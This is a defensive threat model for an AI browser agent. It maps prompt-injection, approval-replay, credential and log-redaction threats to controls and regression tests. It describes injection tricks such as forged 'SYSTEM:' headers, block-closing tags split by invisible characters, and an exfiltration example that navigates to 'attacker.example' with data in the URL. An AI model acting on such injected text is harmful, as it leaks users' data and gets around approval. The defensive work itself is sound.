# Credential and injection threat model (#13)

This document maps each credential and injection threat to the control that
stops it and to a **deterministic regression oracle**: a test file and the
assertion that fails if the control regresses. It complements the residual
risk register in [SECURITY.md](SECURITY.md#threat-model-and-residual-risk-register)
and does not replace it. Fixtures are synthetic
([adversarialFixtures.ts](../tests/security/adversarialFixtures.ts)); no test
makes a network call to a real provider.

Scope: page content and model output reaching tool calls, the approval
lifecycle, credential origin binding, and audit/log output. The broader
prompt-injection corpus (many phrasings, languages and encodings) is tracked
separately in #27. Screenshot transfer (#15, T7) and project memory (#10, T8)
are mapped to their existing oracles below.

## Trust boundaries and typed contracts

| Boundary | Untrusted input | Contract (source) |
|---|---|---|
| Page → model prompt | titles, headings, element names/values, extracted text, frame URLs | `AgentContext` rendered by `renderContext`; page text only inside `<untrusted_page_content>` after `sanitizeUntrusted` ([ContextManager.ts](../src/agent/context/ContextManager.ts)) |
| Model → browser | tool calls (`ToolCall`) | `parseDecision(call, toolsFor(kind))` → `AgentDecision` / `BrowserAction` ([browserTools.ts](../src/agent/tools/browserTools.ts)) |
| Browser action → page | `BrowserAction` from user, agent or workflow | `BrowserController.executeAction`: validate → domain policy → `classifyAction` → approval → `staleReason` → perform → audit ([BrowserController.ts](../src/browser/BrowserController.ts), [SecurityPolicy.ts](../src/security/policy/SecurityPolicy.ts), [revalidation.ts](../src/security/approval/revalidation.ts)) |
| User instruction → task authorization (#144) | the instruction's words; page content never | `decideScope` fixes the scope at start from the user's words and the start tab ([scope.ts](../src/agent/scope.ts)); `dispatchRefusal` blocks any non-read action of a read scope, or another tab of a page read, before execution and ends the task as `safety_violation`; the report is computed from records by `computeReport` ([pageRead.ts](../src/agent/pageRead.ts), [ExecutionOrchestrator.ts](../src/agent/orchestrator/ExecutionOrchestrator.ts)) |
| Side panel → background | `resolveApproval { id, approved }` | `ApprovalManager.resolve(id, approved)` ([ApprovalManager.ts](../src/security/approval/ApprovalManager.ts)) |
| Research model → coordinator | researcher answers, replayed exchanges | `coordinatorHandoff`, `recapRelayText` blocks ([prompts.ts](../src/research/prompts.ts), [context.ts](../src/research/context.ts)) |
| Background → provider API | API key | `BoundCredential { secret, origin }`, `credentialFor`, `redirect: 'manual'` ([credentials.ts](../src/security/credentials.ts)) |
| Background → storage / console | audit entries, log records | `redactAction` / `redactUrl` ([AuditLog.ts](../src/security/audit/AuditLog.ts)), `redact` + `scrubSecrets` ([logger.ts](../src/shared/logging/logger.ts)) |
| Background → side panel | timeline entries, approval requests | `summarize`, `forDisplay`, `redactActionForDisplay` ([BrowserController.ts](../src/browser/BrowserController.ts), [AuditLog.ts](../src/security/audit/AuditLog.ts)) |
| Page → screenshot provider | captured image, page URL | `prepareScreenshotTransfer` ([screenshotBoundary.ts](../src/vision/screenshotBoundary.ts)), `look_at_page` masking ([PageVisualizer.ts](../src/vision/PageVisualizer.ts)) |
| Cited page → source verdict (#7) | cited URLs in research answers, redirects, page text of fetched sources | one approval listing the sites; `checkSourceUrl` (private-network refusal) before opening and on the final URL; read-only background tab closed after reading; page text through `sanitizeUntrusted` and used only for matching, never sent to a model; user verdicts never replaced ([SourceVerifier.ts](../src/research/SourceVerifier.ts), [sourceCheck.ts](../src/research/sourceCheck.ts)); oracle: research-source-verifier.test.ts, e2e research-source-check.spec.ts |
| Memory store → model prompt | project memory records | `isTrusted` ([records.ts](../src/storage/memory/records.ts)), `renderVerifiedMemory` ([memory.ts](../src/agent/context/memory.ts)) |
| Page → challenge detector (#157) | widget markup, iframe addresses, document title, headings, page address | `detectChallenge` returns a kind, rule names and `blocking` only, never page text ([challenge.ts](../src/browser/dom/challenge.ts)); a blocking signal pauses the task before any decision ([ExecutionOrchestrator.ts](../src/agent/orchestrator/ExecutionOrchestrator.ts)) |
| Page → signed-in account check (#344) | the text at the selector the owner chose | `accountText` returns text only when exactly one visible element matches; the background compares it with a salted fingerprint ([account.ts](../src/projects/account.ts)). It can only stop or hold a project run, never allow an action. The text is shown once to the owner and not stored or logged. |

## Threats and oracles

Test files: **O** = [threat-model-oracles.test.ts](../tests/unit/threat-model-oracles.test.ts),
**P** = [threat-model-pipeline.test.ts](../tests/integration/threat-model-pipeline.test.ts).
Existing oracles from earlier issues are listed with their own files.

### T1 Page-content prompt injection

| Threat | Control | Oracle |
|---|---|---|
| T1.1 Page text closes the untrusted block (`</untrusted_page_content>`, spaced, upper-case or unterminated at a clip boundary) | `sanitizeUntrusted` replaces any open/close tag variant with `[removed tag]` | O › T1 "neutralises every block escape…": no `<\s*/?\s*untrusted_page_content` survives; agent-reasoning.test.ts › `sanitizeUntrusted` |
| T1.2 Page text imitates a prompt section (`SYSTEM:`, `PLAN:`, `CONSTRAINTS:`, `CURRENT STEP (act):` …) | `sanitizeUntrusted` prefixes every header renderContext emits with `(page text)` | O › T1 "defuses every section header…": no line starts with an own header |
| T1.3 Hostile page snapshot (title/heading/name injection) | All page-derived fields inside one untrusted block per section | O › T1 "a hostile page renders as exactly one untrusted block…": exactly two open/close tags, one `TASK GOAL:` |
| T1.4 Model- or page-derived history lines (rendered **outside** the block) forge sections | History lines pass through `sanitizeUntrusted` | O › T1 "model- or page-derived history lines…" |
| T1.6 Tag break or header split by invisible format characters (`<\u200b/untrusted_page_content>`, `SYS\u200bTEM:`, bidi overrides, soft hyphen, BOM) | `sanitizeUntrusted` removes Unicode `Cf` characters and the combining grapheme joiner first (`stripInvisibleFormatting`, [text.ts](../src/shared/util/text.ts)); ZWJ/ZWNJ between two non-ASCII characters are kept | O › T1.6 "page text: zero-width, soft-hyphen, BOM and bidi-split tags are removed", "…headers split by invisible characters…", "…hostile page with invisible tag breaks…", "legitimate joiners … are kept" |
| T1.5 Page-induced consequential click executes | Policy outside the model; approval in every mode | P › "an agent click on "Delete account" waits for a person even in autonomous mode"; e2e agent.spec.ts "an action induced by page text still hits the approval gate"; orchestrator.test.ts "turns an approval rejection … into a question, never a workaround" |

### T2 Model-output injection reaching tool calls

| Threat | Control | Oracle |
|---|---|---|
| T2.1 Model calls a tool that changes settings, permissions, domain rules or approvals | No such tool exists; unknown tools are refused | O › T2 "offers a closed set of tools…" (exact list), "refuses forged tool calls…" |
| T2.2 Model invents a CSS selector or compound ref | `REF_PATTERN` on every ref | O › T2 "refuses forged tool calls and invented refs…" |
| T2.3 Condition step acts | Read-only tools only | O › T2 "condition steps cannot act…"; agent-tools.test.ts |
| T2.4 Navigation to `javascript:`, `data:`, `chrome://`, `file:` … | `normalizeNavigableUrl` + restricted-page policy | P › "navigation to script, data, browser-internal or file URLs is refused before the tab is touched" |
| T2.5 Typing secrets into password / OTP / card fields | `classifyAction` → `blocked` | O › T2 "typing a password … is blocked"; P › "a password field is never typed into" |
| T2.6 Acting on tabs the task does not own | `taskGuards` (#20) | orchestrator.test.ts "refuses actions on tabs the task does not own" |
| T2.7 A read-only task (#144) clicks, types, submits or navigates (e.g. opens an unrelated menu) | Read-only tools only (`toolsFor(…, { readOnly })`), and every other action is refused before execution (`readOnlyRefusal`); `inspect_page` reads metadata, headings and links without touching the page | read-only-execution.test.ts |
| T2.8 Page text makes the agent carry data to another site in a URL (`navigate https://attacker.example/?d=…`) (#46 audit PI-1) | Agent `navigate`/`openTab` is `sensitive` (always approved) when the host is outside the task's navigation scope, or the query/fragment is longer than 200 characters, one parameter longer than 100, the path longer than 300, one part of it longer than 150 or the host name longer than 100, or the address holds a sign-in name or password (`navigationScopeReason`). Shorter pieces spread over several addresses are not detected. The scope is the task's visited sites, hosts written in the owner's instruction, hosts in a plan the owner approved, and a workflow's `allowedDomains`. A delegated helper's instruction adds nothing. A bare site name ("Wikipedia") does not count, because a host can be chosen to match a common word | security-audit-regressions.test.ts "agent navigation needs approval…"; orchestrator.test.ts "hands each agent navigation the task's navigation scope…", "adds the sites named in a plan…"; address-variants.test.ts |

### T3 Research answers (untrusted model output)

| Threat | Control | Oracle |
|---|---|---|
| T3.1 Researcher answer closes `<untrusted_research_response>` (incl. spaced variants) | `escapeBlock` escapes `<` of any open/close variant | O › T3 "escapes plain, spaced and upper-case…"; research-orchestrator.test.ts "keeps researcher content inside its block…" |
| T3.2 Replayed exchange closes `<earlier_exchange>` | same, in `recapRelayText` | O › T3 "replayed exchanges cannot close their recap block…" |
| T3.3 Session name injects attributes | `attr()` strips `<>"&\n` | O › T3 "a session name cannot inject attributes or tags" |
| T3.5 Researcher answer or replayed exchange closes its block with a tag split by invisible characters | `escapeBlock` matches the tag with invisible characters allowed between letters (`invisibleTolerant`); the answer text is otherwise unchanged | O › T3.5 "research answers: invisible-split tags are escaped…", "replayed exchanges: invisible-split recap tags are escaped" |
| T3.4 Coordinator proposes another project's conversation or folder | Loop isolation (#43) | research-loop-security.test.ts |

### T4 Approval lifecycle

| Threat | Control | Oracle |
|---|---|---|
| T4.1 Late answer approves an expired request | `resolve` settles at/after `expiresAt` as timeout | O › T4 "an answer at the deadline is a timeout…"; approval-and-settings.test.ts (#24) |
| T4.2 Replay of an approval id (second execution, or flipping an answered request) | Ids are single-use; settled ids return `false` | O › T4 "an approval id cannot be replayed…"; P › "replaying an approval id does not authorise a second execution" |
| T4.3 Malformed answer (`"true"`, `1`, `{}`) treated as approval | Only literal `true` approves | O › T4 "a malformed answer … fails closed"; P › "a malformed approval answer does not run the action" |
| T4.4 Approval reused for another page, document or element (mismatched target) | `staleReason` re-reads tab URL, document id and element identity | O › T4 "an approval does not carry over…"; P › "an approval given for one element does not run on another that took its ref"; browser-controller.test.ts (#24) |
| T4.5 Silence treated as consent | Timeout / cancel → rejected | approval-and-settings.test.ts "treats silence as rejection"; P (cancel) |

### T5 Credential origin binding

| Threat | Control | Oracle |
|---|---|---|
| T5.1 Key sent to a lookalike host, origin-in-path, userinfo trick, other port or subdomain | `credentialFor`: exact origin match after URL parsing | O › T5 "never attaches the key to a hostile or downgraded endpoint" |
| T5.2 Key sent over http to a remote host | `secure` only for https or loopback | O › T5 (http fixture); credential-isolation.test.ts |
| T5.3 Malformed stored record yields a key | `readStoredCredential` requires non-empty `secret` and `origin` strings | O › T5 "a stored record with a missing … origin yields no key" |
| T5.4 Key follows a redirect | `redirect: 'manual'`, no retry | credential-isolation.test.ts "never follows a redirect with the key…" |
| T5.5 Key of one provider used for another | Per-origin binding | O › T5 "a key bound to one provider is not sent to another provider"; credential-isolation.test.ts (research sessions) |

### T6 Audit and log redaction

| Threat | Control | Oracle |
|---|---|---|
| T6.1 Typed text (passwords) persisted | `redactAction` keeps the length only; candidate answers (`confidential`, #363) also lose dropdown choices, results and page content in the timeline and audit log | O › T6 "audit records keep only the length…"; P › password case |
| T6.2 Navigation URL with `user:pass@` or `?token=`/`#access_token=` persisted | `redactUrl` in `redactAction` | O › T6 "audit records of navigation drop URL credentials…"; P › T6 |
| T6.3 Secrets in log messages, nested objects or arrays | `createLogger` scrubs `msg`; `redact` recurses into arrays | O › T6 "the logger scrubs secrets in messages, nested objects and arrays" |
| T6.4 Opaque secret without a known shape echoed by a provider | verbatim removal of known secrets | O › T6 "scrubbing removes the verbatim secret…"; credential-isolation.test.ts |
| T6.6 Navigation URL with credentials shown in the timeline or an approval prompt (also schemeless `user:pw@host`) | Timeline summary, result action, evidence, error message and result URL go through `redactNavigationUrl` / `redactUrlsInText`; the approval request carries `redactActionForDisplay(action)`. The executed action keeps the real URL | O › T6.6 "display copies of navigate/openTab drop URL credentials…", "URLs inside free text…"; P › T6.6 "a user navigation runs with the real address…", "an approval prompt for an agent navigation shows a redacted address…" |
| T6.5 Research loop audit carries conversation URLs or message text | loop redaction (#43) | research-loop-security.test.ts "audit entries carry no private conversation URL…" |

### T7 Screenshot boundary (#15)

| Threat | Control | Oracle |
|---|---|---|
| T7.1 Screenshot sent without consent, to a provider other than the consented one, or to one without vision | `transferConsent`: consent is a separate flag bound to `screenshotConsentOrigin`; a pre-#15 boolean is not consent | screenshot-boundary.test.ts › "is separate from capture and bound to the provider origin"; "fails closed: consent off / consent for another provider / provider without vision" |
| T7.2 The UI (or a compromised panel) forges the consent origin | `withScreenshotConsentOrigin` sets the origin from the configured provider in the background | screenshot-boundary.test.ts › "records the provider origin … and the UI cannot forge it" |
| T7.3 Sensitive fields (password, OTP, payment, contact) reach the provider | `planRedaction` + redactor; a redactor that throws, misses a region or returns the original fails closed | screenshot-boundary.test.ts › "covers sensitive and contact fields…", "fails closed when redaction throws, misses a region, or returns the original image"; vision-marks.test.ts › "masks every sensitive field…", "fails closed without the list of sensitive fields…" |
| T7.4 Capture of a blocked/manual-only page, a stale capture or a non-image | domain policy, freshness and format checks | screenshot-boundary.test.ts › "fails closed: blocked domain / manual-only site / old capture / page changed / not an image" |
| T7.5 Consent revoked while redacting | consent re-read after redaction | screenshot-boundary.test.ts › "honours consent revoked while redacting" |
| T7.6 The agent's raw (unmasked) screenshot kept in the side-panel timeline | `withoutAgentImage` | browser-controller.test.ts › "keeps the agent's raw screenshots out of the timeline…" |
| T7.7 Page URL or text around the screenshot forges a section | screenshot URL passes `sanitizeUntrusted`; the image is attached, never inlined | O › T7 "a hostile screenshot URL cannot close a block or forge a section…" |

`look_at_page` does its own masking and consent checks and does not yet check the recorded consent origin (see SECURITY.md, "Screenshot transfer"); that gap is #15's, not covered here.

### T8 Project memory trust rule (#10)

| Threat | Control | Oracle |
|---|---|---|
| T8.1 Memory reaches a model without opt-in | `renderVerifiedMemory` is off by default (`MEMORY_CONTEXT_DEFAULTS.enabled = false`) and not wired into the agent loop | O › T8 "is off by default…"; memory-records.test.ts › "renders nothing unless enabled" |
| T8.2 An unverified, forged, edited, rejected, expired or other-project record is presented as verified | `isTrusted` re-derives trust from current-revision evidence and retention; status field and migrations cannot grant it | O › T8 "untrusted records never render…"; memory-records.test.ts › "trust is re-derived, not read from the status field", "migrates older shapes … cannot smuggle in a trusted status"; memory-store.test.ts › "isolates projects…", "trusted retrieval excludes hypotheses…" |
| T8.3 Verified memory text (originally page or model text) closes its block or forges a section | one untrusted block, `sanitizeUntrusted` (incl. invisible characters) | O › T8 "verified memory text cannot close its block or forge a section, invisible characters included" |
| T8.4 Credentials written to memory and replayed into prompts | `createRecord` refuses credential-shaped text | O › T8 "credential-shaped text is refused at write time…"; memory-records.test.ts › "refuses to store credential-shaped text" |

### T9 Specialized agent delegation (#11, M10 gate 4)

Off unless `agent.delegation.enabled` is literally `true`. New boundary: a coordinator's model output (`delegate_task`) becomes a helper task's instruction, and a helper's result can reach the coordinator and project memory.

| Threat | Control | Oracle |
|---|---|---|
| T9.1 Page text induces the coordinator to delegate a write it may not do | `delegate_task` is offered only to coordinators; roles, grants, budgets, labels, TTLs and priority are code-owned; a helper's grant is cut from the coordinator's (`checkDelegatedGrant`); a writer runs at most `supervised` (plan approval) and every page change still goes through policy and approval | delegation-runtime.test.ts › "a coordinator never changes the page itself; a writer helper writes under its tab lease and still needs plan approval"; delegation-runtime-policy.test.ts › "accepts only reader/writer…" |
| T9.2 A helper writes a tab another agent holds, or keeps writing after its write became uncertain | tab lease with fence before every page change; quarantine until the user decides | delegation-runtime.test.ts › "lease conflict…", "restart mid-write…" |
| T9.3 A helper's unverified output is treated as fact or stored as trusted memory | only promoted (verified) results enter the coordinator's context, inside the untrusted VALUES block; memory writes are hypotheses, only with `memory.enabled` | delegation-runtime.test.ts › "an unverified helper result is not promoted…", "writes a promoted result to project memory … only when memory is enabled" |
| T9.4 Invariant violations or delegation details leak secrets to the audit log | violations and messages pass `redactUrlsInText` | delegation-runtime-policy.test.ts › "writes violations to the audit log, redacted…" |

Residual: a helper's instruction is model output rendered as its task goal. It cannot widen the helper's grant or skip an approval, but a reader helper (read tools include `navigate`) is as exposed to page-induced navigation as any task under the same domain policy.

### T10 Human-verification challenges (#157)

A page can show a reCAPTCHA, hCaptcha, Cloudflare Turnstile or interstitial check. BrowserAgent never solves, scripts or bypasses one; the task waits for the owner. See [HUMAN-VERIFICATION.md](HUMAN-VERIFICATION.md).

| Threat | Control | Oracle |
|---|---|---|
| T10.1 The agent clicks, types into or reads into a challenge widget | `ElementLocator.locate` refuses any element inside a widget (`POLICY_BLOCKED`); challenge frames are refused by `framePolicy` and `classifyAction` | challenge-detector.test.ts › "the locator refuses an element inside a widget, by ref and by name", "challenge frames are never read and never acted in"; e2e human-verification.spec.ts (no widget click) |
| T10.2 The agent keeps acting on, or retrying against, a challenge page | a blocking challenge in the snapshot pauses the task before any model call; page loads and failed actions are followed by a check; the same site asking again within 10 minutes is never resumed automatically | human-verification.test.ts › "pauses before any decision…", "a challenge that appears after an action stops further actions…", "repeat prevention…" |
| T10.3 "Continue" is used to skip the check | `answer` on a verification re-checks the page; a challenge still showing keeps the task waiting | human-verification.test.ts › "…Continue is checked, never taken on trust" |
| T10.4 A notification leaks a private address or page content | the notification is optional (opt-in setting plus optional permission) and names the host only; evidence holds rule names only | verification-service.test.ts › "system notification: host only…"; challenge-detector.test.ts › "evidence names rules only, never page text" |
| T10.5 Look-alike page content (an article about CAPTCHAs, a quoted phrase) pauses tasks | body text never counts; headings only on short pages, outside articles; invisible markers are reported as not blocking | challenge-detector.test.ts › "look-alikes are not challenges" |
| T10.6 Completion detection in a research loop skips an owner decision or sends twice | only a first-time CAPTCHA hold qualifies; pauses, sign-in, confirmations, uncertain sends and repeated checks wait for the owner; the tab is only read, and the Resume path checks it again. While the rest of the wave goes on, a held session's page is skipped by every step and the wave barrier stays closed | research-challenge-resume.test.ts, research-session-hold.test.ts |

Residual: detection is selector- and title-based; a challenge with unknown markup is not detected and then depends on the model's prompt rule (ask the user) and the approval gate. Live third-party challenges were never exercised.

## Defects found and fixed in #13

Each fix is minimal; each has an oracle above that fails without the fix (checked against `main` at `e4aa2bf`; the affected sources are unchanged at `99a858a`) and passes now.

1. **History lines could forge prompt sections.** `sanitizeUntrusted` defused only `TASK GOAL`, `CURRENT STEP`, `SECURITY`, `SYSTEM`, `INSTRUCTIONS`. History lines (model `reason`/`evidence`, verification evidence) are rendered outside the untrusted block, so a line such as `CONSTRAINTS:` or `PLAN:` after a newline read as the prompt's own section. Now every header `renderContext` emits, and the opt-in `VERIFIED PROJECT MEMORY` section (#10), is defused (T1.2, T1.4).
2. **Spaced or unterminated block tags.** `</untrusted_page_content` without `>` (e.g. at a clip boundary) was kept; research `escapeBlock` (both `untrusted_research_response` and `earlier_exchange`) missed `< /tag` and `</ tag` variants (T1.1, T3.1, T3.2).
3. **Malformed approval answers.** `ApprovalManager.resolve` approved any truthy value (`"false"` as a string approved). Only literal `true` approves now (T4.3).
4. **Credentials in audited navigation URLs.** `navigate`/`openTab` URLs were persisted verbatim, including `user:password@` and token query/fragment parameters. They are redacted now (T6.2).
5. **Logger gaps.** `redact` did not look inside arrays, and the message string was not scrubbed (T6.3).

Follow-up round (branch `claude/modest-bell-2xwefv-13b`), each failing on `main` at `a8357bc` without the fix:

6. **Invisible characters split markers.** A zero-width, soft-hyphen, BOM or bidi control character inside `</untrusted_page_content>`, `</untrusted_research_response>`, `</earlier_exchange>` or a section header passed the ASCII patterns (T1.6, T3.5, T8.3). Page and memory text now loses them before defusing; research blocks match the tag with them allowed between letters, leaving the answer text unchanged.
7. **Credentials in the side panel.** Timeline entries and approval requests showed `user:password@` and token parameters of navigation URLs, in the summary, the result's action, URL and evidence, and validation errors. The panel's copies are redacted now; the executed action and the caller's result keep the real address (T6.6).

## Residual risks (not covered by deterministic oracles)

* Pattern-based scrubbing cannot recognise every vendor key format; the verbatim secret is removed only where the caller knows it.
* `sanitizeUntrusted` works on ASCII markers after removing invisible format characters. Homoglyphs, fullwidth or other look-alike brackets, variation selectors and translated headers are not normalised; the model may still be persuaded by text that stays inside the block. Policy and approval outside the model remain the actual control (#27 tracks the corpus).
* A model-written history line can still start with `USER:`/`ACTION` after a newline; these prefixes are not defused because genuine entries use them. The model cannot act on them without passing policy and approval.
* The approval check-then-act window and identical-identity elements (see SECURITY.md #24) remain.
* Timeline entries and approval prompts redact navigation credentials (T6.6), but the tab chip, task log and `listTabs` results show tab URLs as the browser reports them; history sent to the provider contains the URLs the model itself chose and the page URL. Redaction is pattern-based (userinfo and known token parameter names).
* A local attacker with access to the browser profile can read `chrome.storage.local`.
* Human-verification detection (#157) recognises known widgets and interstitials only; a research loop held only by a check continues by itself once its bound tab shows the conversation again (owner setting); every other hold waits for the owner.

## Running the oracles

```
npx vitest run tests/unit/threat-model-oracles.test.ts tests/integration/threat-model-pipeline.test.ts
```

They also run in `npm test`.
